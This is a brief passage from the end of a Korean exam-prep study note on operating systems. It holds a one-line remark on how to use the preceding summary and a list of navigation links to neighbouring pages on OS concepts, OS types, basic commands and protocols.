이상의 요약은 §1~§8 본문과 §9.1~§9.7 부록 전체를 응축한 시험용 요약이므로, 부록 첫 독해 시에는 건너뛰고 본문을 먼저 읽은 뒤 복습 단계에서 이 절만 다시 훑는 방식이 효율적이다.

## 관련 항목

- [이전: 운영체제 기본명령어](1_1_3_운영체제_기본명령어.md)
- [다음: 프로토콜](1_2_1_프로토콜.md)
- **같은 중영역 항목**:
  - [운영체제 개념](1_1_1_운영체제_개념.md)
  - [운영체제 종류 및 특징](1_1_2_운영체제_종류_및_특징.md)
  - [운영체제 기본명령어](1_1_3_운영체제_기본명령어.md)
